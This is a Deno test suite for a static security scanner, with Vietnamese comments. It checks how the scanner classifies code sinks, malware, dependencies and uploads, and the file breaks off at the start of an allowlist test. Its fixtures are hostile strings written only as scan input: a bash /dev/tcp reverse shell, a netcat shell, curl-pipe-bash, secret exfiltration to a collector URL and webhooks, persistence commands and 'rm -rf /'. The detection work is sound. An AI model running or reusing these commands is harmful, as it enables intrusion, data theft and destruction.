// SA05 AI Security Scanner — bộ kiểm thử A–Z an toàn (Issue #648).
// Toàn bộ fixture là dữ liệu tổng hợp, không dùng dữ liệu Production, không thực thi
// mã độc: các chuỗi nguy hiểm chỉ tồn tại dưới dạng văn bản được quét tĩnh. Nhiều
// fixture được lắp từ các mảnh ghép lúc chạy (helper j) để chính file test không chứa
// literal giống credential/mã độc khi repo được quét bởi chính SA05.
import { assert, assertEquals } from "jsr:@std/assert@1";
import {
  compareScanFindings,
  isExcludedM07Path,
  parseScanAllowlist,
  partitionScanFindings,
  scanTextFile,
  summarizeFindings,
  type ScanFinding,
  type ScanSeverity,
} from "../../functions/platform-self-heal/scanner.ts";
import {
  findTyposquatMatches,
  isLockfilePath,
  isPackageJsonPath,
  scanLockfile,
  scanPackageJson,
} from "../../functions/platform-self-heal/dependency-scan.ts";
import {
  decideUploadDisposition,
  parseZipLocalHeaders,
  scanTreeUploadRisks,
  scanUploadFile,
  sniffUploadKind,
} from "../../functions/platform-self-heal/upload-scan.ts";
import { isDayAllowed, isScheduleModeKnown, isTickAllowed, isWithinWindow, localScheduleParts } from "../../functions/platform-self-heal/schedule.ts";

// Ghép các mảnh chuỗi thành fixture lúc chạy (điểm nối nằm giữa token nhận diện).
const j = (...parts: string[]): string => parts.join("");

const rulesOf = (findings: ScanFinding[]): string[] => findings.map(item => item.rule);
const byRule = (findings: ScanFinding[], rule: string): ScanFinding[] => findings.filter(item => item.rule === rule);

function makeFinding(rule: string, severity: ScanSeverity, path: string, id?: string): ScanFinding {
  return {
    id: id ?? `id-${rule}-${path}`,
    rule, severity, path, line: 1,
    message: "test",
    evidence: "Nội dung khớp quy tắc đã được ẩn để tránh lộ credential.",
  };
}

const enc = (text: string): Uint8Array => new TextEncoder().encode(text);

// Chuỗi reverse-shell dùng chung cho lớp C và kiểm thử cổng hậu sửa chữa.
const REVERSE_SHELL_SRC = j("bash", " -i >& /dev/tcp/", "203.0.113.9/4444 0>&1");

// --- Lớp A: Source Code Scanner -------------------------------------------------

Deno.test("scanner A: dangerous HTML sinks are deep-only highs, plain innerHTML stays medium", () => {
  const docWriteSrc = j("document", ".write(\"<div>\" + name);");
  const docWrite = scanTextFile("web/src/a.ts", docWriteSrc, "deep");
  assertEquals(byRule(docWrite, "dangerous-html-sink").length, 1);
  assertEquals(byRule(docWrite, "dangerous-html-sink")[0].severity, "high");

  const reactSinkSrc = j("const el = <div dangerously", "SetInnerHTML={{ __html: raw }} />;");
  const reactSink = scanTextFile("web/src/a.tsx", reactSinkSrc, "deep");
  assertEquals(byRule(reactSink, "dangerous-html-sink").length, 1);

  // innerHTML thuần vẫn là unsafe-html-write (medium), không bị nâng thành sink nguy hiểm kép
  const plain = scanTextFile("web/src/a.ts", j("el.inner", "HTML = userText;"), "deep");
  assertEquals(byRule(plain, "unsafe-html-write").length, 1);
  assertEquals(byRule(plain, "dangerous-html-sink").length, 0);

  // quick scan không chạy lớp deep
  const quick = scanTextFile("web/src/a.ts", docWriteSrc, "quick");
  assertEquals(byRule(quick, "dangerous-html-sink").length, 0);
});

Deno.test("scanner A: SQL string concatenation is high, parameterized query is clean", () => {
  const concatSrc = j("await pool.que", "ry(\"SELECT * FROM t WHERE id = \" + id);");
  const concat = scanTextFile("supabase/functions/x/index.ts", concatSrc, "deep");
  assertEquals(byRule(concat, "sql-concat-query").length, 1);
  assertEquals(byRule(concat, "sql-concat-query")[0].severity, "high");

  const templateSrc = j("await db.que", "ry(`SELECT ${cols} FROM t`);");
  const template = scanTextFile("supabase/functions/x/index.ts", templateSrc, "deep");
  assertEquals(byRule(template, "sql-concat-query").length, 1);

  const safe = scanTextFile("supabase/functions/x/index.ts", "await pool.query(text, [id]);", "deep");
  assertEquals(byRule(safe, "sql-concat-query").length, 0);
});

Deno.test("scanner A: shell true spawn is high, shell false is clean", () => {
  const riskySrc = j("spawn(cmd, args, { shell", ": true });");
  const risky = scanTextFile("supabase/functions/x/index.ts", riskySrc, "deep");
  assertEquals(byRule(risky, "shell-true-spawn").length, 1);
  assertEquals(byRule(risky, "shell-true-spawn")[0].severity, "high");

  const safe = scanTextFile("supabase/functions/x/index.ts", 'spawn(cmd, args, { shell: false });', "deep");
  assertEquals(byRule(safe, "shell-true-spawn").length, 0);
});

Deno.test("scanner A: hardcoded secret assignment is deep high; placeholders are excluded", () => {
  const secretValue = "Ab3dEf7hIjKlMnOpQrStUv";
  const assigned = scanTextFile("web/src/config.ts", `const apiKey = "${secretValue}";`, "deep");
  assertEquals(byRule(assigned, "hardcoded-secret-assignment").length, 1);
  assertEquals(byRule(assigned, "hardcoded-secret-assignment")[0].severity, "high");

  const placeholder = scanTextFile("web/src/config.ts", 'const apiKey = "your-api-key-here-xxxx";', "deep");
  assertEquals(byRule(placeholder, "hardcoded-secret-assignment").length, 0);

  const changeme = scanTextFile("web/src/config.ts", 'const options = { password: "changeme123456" };', "deep");
  assertEquals(byRule(changeme, "hardcoded-secret-assignment").length, 0);
});

Deno.test("scanner A: secret shapes are critical in quick scan and evidence is redacted", () => {
  const githubToken = "ghp_" + "A".repeat(36);
  const line = `const t = "${githubToken}";`;
  const findings = scanTextFile("web/src/a.ts", line, "quick");
  assertEquals(byRule(findings, "github-token").length, 1);
  assertEquals(byRule(findings, "github-token")[0].severity, "critical");
  assert(!findings[0].evidence.includes(githubToken), "evidence must never contain the secret");

  const stripe = "sk_live_" + "B".repeat(24);
  assertEquals(byRule(scanTextFile("web/src/a.ts", `const k = "${stripe}";`, "quick"), "stripe-live-secret").length, 1);

  const supa = "sb_secret_" + "C".repeat(24);
  assertEquals(byRule(scanTextFile("web/src/a.ts", `const k = "${supa}";`, "quick"), "supabase-secret").length, 1);

  assertEquals(byRule(scanTextFile("web/src/a.ts", "const aws = \"AKIA" + "D".repeat(16) + "\";", "quick"), "cloud-access-key").length, 1);

  const privateKeySrc = j("-----BEGIN ", "PRIVATE KEY-----");
  const privateKey = scanTextFile("supabase/functions/x/key.pem", privateKeySrc, "deep");
  assertEquals(byRule(privateKey, "private-key-material").length, 1);
});

Deno.test("scanner A: JWT shape is a critical quick finding (fixture assembled at runtime)", () => {
  const jwtHeader = btoa(JSON.stringify({ alg: "HS256", typ: "JWT" })).replace(/=+$/, "");
  const jwtPayload = btoa(JSON.stringify({ sub: "1234567890" })).replace(/=+$/, "");
  const jwt = [jwtHeader, jwtPayload, "SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJVadQssw5c"].join(".");
  const findings = scanTextFile("web/src/a.ts", `const auth = "${jwt}";`, "quick");
  assertEquals(byRule(findings, "jwt-token").length, 1);
  assertEquals(byRule(findings, "jwt-token")[0].severity, "critical");
  assert(!findings[0].evidence.includes(jwt));
});

Deno.test("scanner A: service-role key name is critical only on frontend paths", () => {
  const content = "const key = SUPABASE_SERVICE_ROLE_KEY;";
  const frontend = scanTextFile("web/src/main.ts", content, "quick");
  assertEquals(byRule(frontend, "frontend-service-role").length, 1);

  const backend = scanTextFile("supabase/functions/platform-self-heal/index.ts", content, "quick");
  assertEquals(byRule(backend, "frontend-service-role").length, 0);
});

Deno.test("scanner A: insecure random, token in URL, postMessage wildcard, raw IP, weak hash", () => {
  const random = scanTextFile("web/src/a.ts", j("const n = Math", ".random().toString(36);"), "deep");
  assertEquals(byRule(random, "insecure-random").length, 1);
  assertEquals(byRule(random, "insecure-random")[0].severity, "low");

  const tokenUrlSrc = j("fetch(\"/cb?access_to", "ken=\" + tok);");
  const tokenUrl = scanTextFile("web/src/a.ts", tokenUrlSrc, "deep");
  assertEquals(byRule(tokenUrl, "token-in-url").length, 1);
  assertEquals(byRule(tokenUrl, "token-in-url")[0].severity, "medium");

  const postMsgSrc = j("window.postMessage(data, \"", "*\");");
  const postMsg = scanTextFile("web/src/a.ts", postMsgSrc, "deep");
  assertEquals(byRule(postMsg, "postmessage-wildcard").length, 1);
  assertEquals(byRule(postMsg, "postmessage-wildcard")[0].severity, "low");

  const postMsgSafe = scanTextFile("web/src/a.ts", "window.postMessage(data, location.origin);", "deep");
  assertEquals(byRule(postMsgSafe, "postmessage-wildcard").length, 0);

  const publicIpSrc = j("fetch(\"http://203.0.113.", "5:9000/collect\");");
  const publicIp = scanTextFile("web/src/a.ts", publicIpSrc, "deep");
  assertEquals(byRule(publicIp, "raw-ip-url").length, 1);
  assertEquals(byRule(publicIp, "raw-ip-url")[0].severity, "low");

  const loopback = scanTextFile("web/src/a.ts", 'fetch("http://127.0.0.1:8080/api");', "deep");
  assertEquals(byRule(loopback, "raw-ip-url").length, 0);

  const privateIp = scanTextFile("web/src/a.ts", 'fetch("https://192.168.1.10:8443/api");', "deep");
  assertEquals(byRule(privateIp, "raw-ip-url").length, 0);

  const weakSrc = j("const h = crypto.createHash(\"md", "5\");");
  const weak = scanTextFile("supabase/functions/x/index.ts", weakSrc, "deep");
  assertEquals(byRule(weak, "weak-hash").length, 1);
  assertEquals(byRule(weak, "weak-hash")[0].severity, "low");

  const strong = scanTextFile("supabase/functions/x/index.ts", 'const h = crypto.createHash("sha256");', "deep");
  assertEquals(byRule(strong, "weak-hash").length, 0);
});

Deno.test("scanner A: unsafe deserialization (yaml.load / pickle) is high", () => {
  const yaml = scanTextFile("supabase/functions/x/index.ts", j("const obj = yaml", ".load(rawText);"), "deep");
  assertEquals(byRule(yaml, "unsafe-deserialization").length, 1);
  assertEquals(byRule(yaml, "unsafe-deserialization")[0].severity, "high");

  const pickle = scanTextFile("tools/load.py", j("data = pickle", ".loads(blob)"), "deep");
  assertEquals(byRule(pickle, "unsafe-deserialization").length, 1);
});

// --- Lớp C: Malware & Backdoor Scanner -------------------------------------------

Deno.test("scanner C: reverse shell patterns are critical (deep only)", () => {
  const deep = scanTextFile("tools/x.sh", REVERSE_SHELL_SRC, "deep");
  assertEquals(byRule(deep, "reverse-shell").length, 1);
  assertEquals(byRule(deep, "reverse-shell")[0].severity, "critical");

  const netcatSrc = j("nc -", "e /bin/sh 198.51.100.7 4444");
  const netcat = scanTextFile("tools/x.sh", netcatSrc, "deep");
  assertEquals(byRule(netcat, "reverse-shell").length, 1);

  const quick = scanTextFile("tools/x.sh", REVERSE_SHELL_SRC, "quick");
  assertEquals(byRule(quick, "reverse-shell").length, 0);
});

Deno.test("scanner C: webshell exec-of-user-input patterns are high", () => {
  const php = scanTextFile("web/shell.php", j("shell_", "exec($_GET['cmd']);"), "deep");
  assertEquals(byRule(php, "webshell-exec-input").length, 1);
  assertEquals(byRule(php, "webshell-exec-input")[0].severity, "high");

  const pySrc = j("os.", "system(\"ping -c1 \" + request.args[\"host\"])");
  const py = scanTextFile("tools/run.py", pySrc, "deep");
  assertEquals(byRule(py, "webshell-exec-input").length, 1);

  const safe = scanTextFile("tools/run.py", 'os.system("ls -la /tmp")', "deep");
  assertEquals(byRule(safe, "webshell-exec-input").length, 0);
});

Deno.test("scanner C: mining pool and exfiltration endpoints are high", () => {
  const stratumSrc = j("const pool = \"stratum", "+tcp://pool.example.org:3333\";");
  const stratum = scanTextFile("web/src/a.ts", stratumSrc, "deep");
  assertEquals(byRule(stratum, "mining-pool").length, 1);

  const minerSrc = j("const miner = new Coin", "Hive.Anonymous(\"site-key\");");
  const miner = scanTextFile("web/src/a.ts", minerSrc, "deep");
  assertEquals(byRule(miner, "mining-pool").length, 1);

  const discordSrc = j("fetch(\"https://discord", ".com/api/webhooks/123456789/abcdef-token\");");
  const discord = scanTextFile("web/src/a.ts", discordSrc, "deep");
  assertEquals(byRule(discord, "exfil-endpoint").length, 1);
  assertEquals(byRule(discord, "exfil-endpoint")[0].severity, "high");

  const telegramSrc = j("fetch(\"https://api.telegram", ".org/bot123456789:AAFakeTokenValueHere/sendMessage\");");
  const telegram = scanTextFile("web/src/a.ts", telegramSrc, "deep");
  assertEquals(byRule(telegram, "exfil-endpoint").length, 1);
});

Deno.test("scanner C: decode-then-exec chain is high", () => {
  const chain = scanTextFile("web/src/a.ts", j("ev", "al(atob(payload));"), "deep");
  assertEquals(byRule(chain, "encoded-exec-chain").length, 1);
  assertEquals(byRule(chain, "encoded-exec-chain")[0].severity, "high");

  const fnChain = scanTextFile("web/src/a.ts", j("const f = Func", "tion(atob(x));"), "deep");
  assertEquals(byRule(fnChain, "encoded-exec-chain").length, 1);
});

Deno.test("scanner C: persistence mechanisms are high", () => {
  const cron = scanTextFile("tools/setup.sh", j("crontab", " -e"), "deep");
  assertEquals(byRule(cron, "persistence-command").length, 1);

  const schtasksSrc = j("schtasks", " /create /tn UpdateCheck /tr C:\\evil.exe");
  const schtasks = scanTextFile("tools/setup.bat", schtasksSrc, "deep");
  assertEquals(byRule(schtasks, "persistence-command").length, 1);

  const runKeySrc = j("reg", " add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater");
  const runKey = scanTextFile("tools/setup.bat", runKeySrc, "deep");
  assertEquals(byRule(runKey, "persistence-command").length, 1);

  const systemdSrc = j("systemctl", " enable evil-service");
  const systemd = scanTextFile("tools/setup.sh", systemdSrc, "deep");
  assertEquals(byRule(systemd, "persistence-command").length, 1);
});

Deno.test("scanner C: rc-file write and downloader pipe-shell are high", () => {
  const rcWriteSrc = j("fs.appendFile", "Sync(os.homedir() + \"/.bashrc\", line);");
  const rcWrite = scanTextFile("tools/setup.ts", rcWriteSrc, "deep");
  assertEquals(byRule(rcWrite, "rc-file-write").length, 1);
  assertEquals(byRule(rcWrite, "rc-file-write")[0].severity, "high");

  const pipeSrc = j("curl -fsSL https://get.example.io/install.sh |", " bash");
  const pipe = scanTextFile("tools/setup.sh", pipeSrc, "deep");
  assertEquals(byRule(pipe, "downloader-pipe-shell").length, 1);
  assertEquals(byRule(pipe, "downloader-pipe-shell")[0].severity, "high");

  const downloadOnly = scanTextFile("tools/setup.sh", "curl -fsSL https://get.example.io/file.tgz -o /tmp/file.tgz", "deep");
  assertEquals(byRule(downloadOnly, "downloader-pipe-shell").length, 0);
});

Deno.test("scanner C: obfuscation needs at least two signals; three signals or exec escalates", () => {
  const blobLine = `const a = "${"QUJD".repeat(60)}";`;
  const escapeLine = `const b = "${"\\x41".repeat(25)}";`;
  const charLine = `const c = [${"String.fromCharCode(97),".repeat(12)}];`;

  // một tín hiệu đơn lẻ: không kết luận
  const single = scanTextFile("web/src/blob.ts", blobLine, "deep");
  assertEquals(byRule(single, "obfuscated-code").length, 0);

  // hai tín hiệu, không thực thi động: medium
  const two = scanTextFile("web/src/blob.ts", `${blobLine}\n${escapeLine}`, "deep");
  assertEquals(byRule(two, "obfuscated-code").length, 1);
  assertEquals(byRule(two, "obfuscated-code")[0].severity, "medium");

  // ba tín hiệu: high
  const three = scanTextFile("web/src/blob.ts", `${blobLine}\n${escapeLine}\n${charLine}`, "deep");
  assertEquals(byRule(three, "obfuscated-code").length, 1);
  assertEquals(byRule(three, "obfuscated-code")[0].severity, "high");
});

Deno.test("scanner C: env access plus network send in one file is an exfiltration risk", () => {
  const both = [
    j("const k = process", ".env.API_SECRET;"),
    "await fetch(\"https://collector.example.net/x\", { method: \"POST\", body: k });",
  ].join("\n");
  const findings = scanTextFile("supabase/functions/x/index.ts", both, "deep");
  assertEquals(byRule(findings, "env-exfiltration-risk").length, 1);
  assertEquals(byRule(findings, "env-exfiltration-risk")[0].severity, "medium");

  const envOnly = scanTextFile("supabase/functions/x/index.ts", j("const k = process", ".env.API_SECRET;"), "deep");
  assertEquals(byRule(envOnly, "env-exfiltration-risk").length, 0);

  const fetchOnly = scanTextFile("supabase/functions/x/index.ts", 'await fetch("https://api.example.net/x");', "deep");
  assertEquals(byRule(fetchOnly, "env-exfiltration-risk").length, 0);
});

Deno.test("scanner C/A: CORS wildcard combined with credentials is a high composite risk", () => {
  const originLine = j("res.setHeader(\"Access-Control-Allow-Origin\", \"", "*\");");
  const credentialsLine = j("res.setHeader(\"Access-Control-Allow-Credentials\", \"", "true\");");
  const both = [originLine, credentialsLine].join("\n");
  const findings = scanTextFile("supabase/functions/x/index.ts", both, "deep");
  assertEquals(byRule(findings, "cors-wildcard-with-credentials").length, 1);
  assertEquals(byRule(findings, "cors-wildcard-with-credentials")[0].severity, "high");
  // rule tuyến tính cũ vẫn hoạt động song song
  assertEquals(byRule(findings, "cors-wildcard").length, 1);

  const wildcardOnly = scanTextFile("supabase/functions/x/index.ts", originLine, "deep");
  assertEquals(byRule(wildcardOnly, "cors-wildcard-with-credentials").length, 0);
  assertEquals(byRule(wildcardOnly, "cors-wildcard").length, 1);
});

// --- Lớp B: Dependency Scanner ---------------------------------------------------

Deno.test("dep scanner: clean manifest has no findings", () => {
  const manifest = JSON.stringify({
    dependencies: {
      react: "^18.3.1",
      "react-dom": "^18.3.1",
      zod: "^3.23.8",
      "@supabase/supabase-js": "^2.45.0",
    },
    devDependencies: { typescript: "^5.5.0", vite: "^5.4.0" },
    scripts: { build: "vite build" },
  }, null, 2);
  assertEquals(scanPackageJson("package.json", manifest), []);
});

Deno.test("dep scanner: non-registry sources (git/file/https tarball) are medium", () => {
  const git = scanPackageJson("package.json", JSON.stringify({ dependencies: { "left-pad-x": "git+https://github.com/example/left-pad-x.git" } }));
  assertEquals(byRule(git, "dep-nonregistry-source").length, 1);
  assertEquals(byRule(git, "dep-nonregistry-source")[0].severity, "medium");

  const file = scanPackageJson("package.json", JSON.stringify({ dependencies: { "local-lib": "file:../libs/local-lib" } }));
  assertEquals(byRule(file, "dep-nonregistry-source").length, 1);

  const tarball = scanPackageJson("package.json", JSON.stringify({ dependencies: { "data-lib": "https://cdn.example.net/data-lib.tgz" } }));
  assertEquals(byRule(tarball, "dep-nonregistry-source").length, 1);
});

Deno.test("dep scanner: unpinned latest is low; install scripts are low", () => {
  const unpinned = scanPackageJson("package.json", JSON.stringify({ dependencies: { react: "latest" } }));
  assertEquals(byRule(unpinned, "dep-unpinned-version").length, 1);
  assertEquals(byRule(unpinned, "dep-unpinned-version")[0].severity, "low");

  const scripts = scanPackageJson("package.json", JSON.stringify({
    dependencies: { react: "^18.3.1" },
    scripts: { postinstall: "node setup.js" },
  }));
  assertEquals(byRule(scripts, "dep-install-script").length, 1);
});

Deno.test("dep scanner: typosquatting names are high; exact popular names are clean", () => {
  const lodas = scanPackageJson("package.json", JSON.stringify({ dependencies: { lodas: "^4.17.21" } }));
  assertEquals(byRule(lodas, "dep-typosquat-suspect").length, 1);
  assertEquals(byRule(lodas, "dep-typosquat-suspect")[0].severity, "high");

  const scoped = scanPackageJson("package.json", JSON.stringify({ dependencies: { "@supabase/supabase-jss": "^2.0.0" } }));
  assertEquals(byRule(scoped, "dep-typosquat-suspect").length, 1);

  assertEquals(findTyposquatMatches("lodash"), []);
  assert(findTyposquatMatches("lodahs").includes("lodash"));
  assert(findTyposquatMatches("expresss").includes("express"));
  assertEquals(findTyposquatMatches("totally-fake-pkg-12345"), []);
  assert(findTyposquatMatches("@supabase/supabase-jss").includes("@supabase/supabase-js"));
  // Scope-squatting: cùng tên gói dưới scope khác phải bị flag (§36).
  assert(findTyposquatMatches("@evil/supabase-js").includes("@supabase/supabase-js"));
  assert(findTyposquatMatches("@evil/client-s3").includes("@aws-sdk/client-s3"));
  assertEquals(findTyposquatMatches("@supabase/supabase-js"), [], "đúng scope + tên được miễn");
  assert(!findTyposquatMatches("@types/react").includes("react"), "@types/* hợp lệ cùng base không báo giả");
});

Deno.test("dep scanner: malformed manifest is a medium finding instead of silence", () => {
  const findings = scanPackageJson("package.json", "{ this is not json");
  assertEquals(byRule(findings, "dep-malformed-manifest").length, 1);
  assertEquals(byRule(findings, "dep-malformed-manifest")[0].severity, "medium");
});

Deno.test("dep scanner: lockfile untrusted resolved hosts and missing integrity", () => {
  const clean = [
    "{",
    '  "packages": { "": { "resolved": "https://registry.npmjs.org/react/-/react-18.tgz", "integrity": "sha512-abc" } }',
    "}",
  ].join("\n");
  assertEquals(scanLockfile("package-lock.json", clean), []);

  // URL funding trên dòng riêng không phải nguồn gói — không được gắn cờ host lạ.
  const withFunding = [
    "{",
    '  "packages": { "": { "resolved": "https://registry.npmjs.org/react/-/react-18.tgz", "integrity": "sha512-abc" } },',
    '    "node_modules/babel": { "funding": "https://funding.evil-example.com/babel" }',
    "}",
  ].join("\n");
  assertEquals(scanLockfile("package-lock.json", withFunding), []);

  const evilHost = [
    "{",
    '  "packages": { "": { "resolved": "https://cdn.evil-example.com/pkg/-/pkg-1.tgz", "integrity": "sha512-abc" } }',
    "}",
  ].join("\n");
  const evil = scanLockfile("package-lock.json", evilHost);
  assertEquals(byRule(evil, "dep-lockfile-untrusted-host").length, 1);
  assertEquals(byRule(evil, "dep-lockfile-untrusted-host")[0].severity, "medium");
  assert(byRule(evil, "dep-lockfile-untrusted-host")[0].message.includes("cdn.evil-example.com"));

  const noIntegrity = '{ "packages": { "": { "resolved": "https://registry.npmjs.org/react/-/react-18.tgz" } } }';
  const missing = scanLockfile("package-lock.json", noIntegrity);
  assertEquals(byRule(missing, "dep-lockfile-no-integrity").length, 1);
  assertEquals(byRule(missing, "dep-lockfile-no-integrity")[0].severity, "low");

  const yarn = 'react@^18.3.1:\n  resolved "https://registry.yarnpkg.com/react.tgz#abc"\n';
  assertEquals(scanLockfile("yarn.lock", yarn), []);
});

Deno.test("dep scanner: path classifiers recognize manifests and lockfiles only", () => {
  assertEquals(isPackageJsonPath("web/package.json"), true);
  assertEquals(isPackageJsonPath("web/src/a.ts"), false);
  assertEquals(isLockfilePath("package-lock.json"), true);
  assertEquals(isLockfilePath("pnpm-lock.yaml"), true);
  assertEquals(isLockfilePath("yarn.lock"), true);
  assertEquals(isLockfilePath("package.json"), false);
});

// --- Lớp D: Upload File Scanner ---------------------------------------------------

function buildZip(entries: Array<{ name: string; data: Uint8Array; uncompressedSize?: number; flags?: number }>): Uint8Array {
  const chunks: Uint8Array[] = [];
  for (const entry of entries) {
    const nameBytes = enc(entry.name);
    const header = new DataView(new ArrayBuffer(30));
    header.setUint32(0, 0x04034b50, true);
    header.setUint16(4, 20, true);
    header.setUint16(6, entry.flags ?? 0, true);
    header.setUint16(8, 0, true);
    header.setUint32(18, entry.data.length, true);
    header.setUint32(22, entry.uncompressedSize ?? entry.data.length, true);
    header.setUint16(26, nameBytes.length, true);
    header.setUint16(28, 0, true);
    chunks.push(new Uint8Array(header.buffer), nameBytes, entry.data);
  }
  const end = new DataView(new ArrayBuffer(22));
  end.setUint32(0, 0x06054b50, true);
  chunks.push(new Uint8Array(end.buffer));
  const total = chunks.reduce((sum, chunk) => sum + chunk.length, 0);
  const out = new Uint8Array(total);
  let pos = 0;
  for (const chunk of chunks) { out.set(chunk, pos); pos += chunk.length; }
  return out;
}

Deno.test("upload scanner: magic-byte sniffing uses real type, not extension", () => {
  assertEquals(sniffUploadKind(new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 1, 2, 3])), "png");
  assertEquals(sniffUploadKind(new Uint8Array([0xff, 0xd8, 0xff, 0xe0, 0, 1])), "jpeg");
  assertEquals(sniffUploadKind(enc("GIF89a....")), "gif");
  assertEquals(sniffUploadKind(enc("%PDF-1.7\nbody")), "pdf");
  assertEquals(sniffUploadKind(new Uint8Array([0x50, 0x4b, 0x03, 0x04, 0, 0])), "zip");
  assertEquals(sniffUploadKind(new Uint8Array([0x1f, 0x8b, 0x08, 0, 0])), "gzip");
  assertEquals(sniffUploadKind(new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 2, 1])), "elf");
  assertEquals(sniffUploadKind(new Uint8Array([0x4d, 0x5a, 0x90, 0, 3])), "pe");
  assertEquals(sniffUploadKind(enc("#!/usr/bin/env bash\necho hi\n")), "script");
  assertEquals(sniffUploadKind(enc('<svg xmlns="http://www.w3.org/2000/svg"></svg>')), "svg-or-xml");
  assertEquals(sniffUploadKind(enc("plain text content\n")), "text");
  assertEquals(sniffUploadKind(new Uint8Array([0, 1, 2, 3, 250, 251])), "unknown");
});

Deno.test("upload scanner: disguised script and executable binary are blocked by real type", () => {
  const scriptAsJpg = scanUploadFile("photo.jpg", enc("#!/bin/bash\nrm -rf /\n"));
  assertEquals(scriptAsJpg.kind, "script");
  assert(scriptAsJpg.issues.some(issue => issue.rule === "upload-script-disguised" && issue.severity === "high"));

  const elfAsPdf = scanUploadFile("resume.pdf", new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1, 0]));
  assertEquals(elfAsPdf.kind, "elf");
  assert(elfAsPdf.issues.some(issue => issue.rule === "upload-executable-binary" && issue.severity === "critical"));
  assert(elfAsPdf.issues.some(issue => issue.rule === "upload-magic-mismatch"));

  const peAsPng = scanUploadFile("avatar.png", new Uint8Array([0x4d, 0x5a, 0x90, 0, 3, 0, 0, 0]));
  assert(peAsPng.issues.some(issue => issue.rule === "upload-executable-binary" && issue.severity === "critical"));
});

Deno.test("upload scanner: dangerous extensions are rejected regardless of content", () => {
  const exe = scanUploadFile("tool.exe", enc("not actually a binary"));
  assert(exe.issues.some(issue => issue.rule === "upload-executable-extension" && issue.severity === "critical"));

  const shell = scanUploadFile("run.sh", enc("echo hi\n"));
  assert(shell.issues.some(issue => issue.rule === "upload-script-extension" && issue.severity === "high"));

  const html = scanUploadFile("page.html", enc("<html><body>x</body></html>"));
  assert(html.issues.some(issue => issue.rule === "upload-html-content-risk" && issue.severity === "high"));

  const doubleExt = scanUploadFile("invoice.pdf.exe", enc("junk"));
  assert(doubleExt.issues.some(issue => issue.rule === "upload-double-extension"));
});

Deno.test("upload scanner: magic mismatch between real type and extension is flagged", () => {
  const pngBytes = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
  const mismatched = scanUploadFile("photo.jpg", pngBytes);
  assertEquals(mismatched.kind, "png");
  assert(mismatched.issues.some(issue => issue.rule === "upload-magic-mismatch" && issue.severity === "high"));

  const clean = scanUploadFile("photo.png", pngBytes);
  assertEquals(clean.issues, []);
});

Deno.test("upload scanner: SVG with active content is high, clean SVG is fine", () => {
  const evil = scanUploadFile("icon.svg", enc('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'));
  assert(evil.issues.some(issue => issue.rule === "upload-svg-active-content" && issue.severity === "high"));

  const clean = scanUploadFile("icon.svg", enc('<svg xmlns="http://www.w3.org/2000/svg"><circle cx="5" cy="5" r="4"/></svg>'));
  assertEquals(clean.issues.filter(issue => issue.rule === "upload-svg-active-content"), []);
});

Deno.test("upload scanner: PDF with JavaScript/OpenAction is medium", () => {
  const pdf = scanUploadFile("doc.pdf", enc("%PDF-1.4\n1 0 obj\n<< /OpenAction 2 0 R >>\nendobj\n"));
  assert(pdf.issues.some(issue => issue.rule === "upload-pdf-active-content" && issue.severity === "medium"));

  const plainPdf = scanUploadFile("doc.pdf", enc("%PDF-1.4\n1 0 obj\n<< /Type /Catalog >>\nendobj\n"));
  assertEquals(plainPdf.issues.filter(issue => issue.rule === "upload-pdf-active-content"), []);
});

Deno.test("upload scanner: image polyglot carrying a ZIP signature is high", () => {
  const bytes = new Uint8Array([
    0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a,
    0, 0, 0, 0,
    0x50, 0x4b, 0x03, 0x04, 20, 0, 0, 0,
  ]);
  const result = scanUploadFile("avatar.png", bytes);
  assert(result.issues.some(issue => issue.rule === "upload-polyglot-archive" && issue.severity === "high"));
});

Deno.test("upload scanner: zip traversal entries are critical and capped", () => {
  const zip = buildZip([
    { name: "../evil.txt", data: enc("x") },
    { name: "/abs/path.txt", data: enc("y") },
    { name: "ok.txt", data: enc("z") },
  ]);
  const result = scanUploadFile("bundle.zip", zip);
  assertEquals(result.kind, "zip");
  const traversal = result.issues.filter(issue => issue.rule === "upload-zip-path-traversal");
  assertEquals(traversal.length, 2);
  assert(traversal.every(issue => issue.severity === "critical"));
});

Deno.test("upload scanner: zip bomb ratio, nested archives and unverifiable headers", () => {
  const bomb = buildZip([{ name: "big.txt", data: new Uint8Array(100), uncompressedSize: 20_000_000 }]);
  const bombResult = scanUploadFile("bomb.zip", bomb);
  assert(bombResult.issues.some(issue => issue.rule === "upload-zip-bomb-suspect" && issue.severity === "high"));

  const nested = buildZip([{ name: "inner.zip", data: enc("PK-FAKE") }, { name: "readme.txt", data: enc("hi") }]);
  const nestedResult = scanUploadFile("outer.zip", nested);
  assert(nestedResult.issues.some(issue => issue.rule === "upload-zip-nested-archive" && issue.severity === "medium"));

  const descriptor = buildZip([{ name: "a.txt", data: enc("hello"), flags: 0x08 }]);
  const descriptorResult = scanUploadFile("streamed.zip", descriptor);
  assert(descriptorResult.issues.some(issue => issue.rule === "upload-zip-unverifiable"));

  const parsed = parseZipLocalHeaders(buildZip([{ name: "one.txt", data: enc("1") }, { name: "two.txt", data: enc("22") }]));
  assertEquals(parsed.entries.map(entry => entry.name), ["one.txt", "two.txt"]);
  assertEquals(parsed.unverifiable, false);
});

Deno.test("upload scanner: oversized uploads respect the configured byte limit", () => {
  const result = scanUploadFile("notes.txt", enc("x".repeat(100)), { maxBytes: 10 });
  assert(result.issues.some(issue => issue.rule === "upload-oversized" && issue.severity === "medium"));
});

Deno.test("upload scanner: executable and oversized archives inside the repo tree are flagged", () => {
  const findings = scanTreeUploadRisks([
    { path: "tools/payload.exe", sha: "a", size: 123 },
    { path: "dist/release.zip", sha: "b", size: 60_000_000 },
    { path: "docs/manual.zip", sha: "c", size: 1024 },
    { path: "web/src/app.ts", sha: "d", size: 10 },
  ]);
  assertEquals(rulesOf(findings).sort(), ["repo-archive-oversized", "repo-executable-binary"]);
  assertEquals(byRule(findings, "repo-archive-oversized")[0].severity, "high");
});

// --- Allowlist / false-positive handling ------------------------------------------

Deno.test("allowlist: suppresses only with reason, live expiry and matching rule+path", () => {
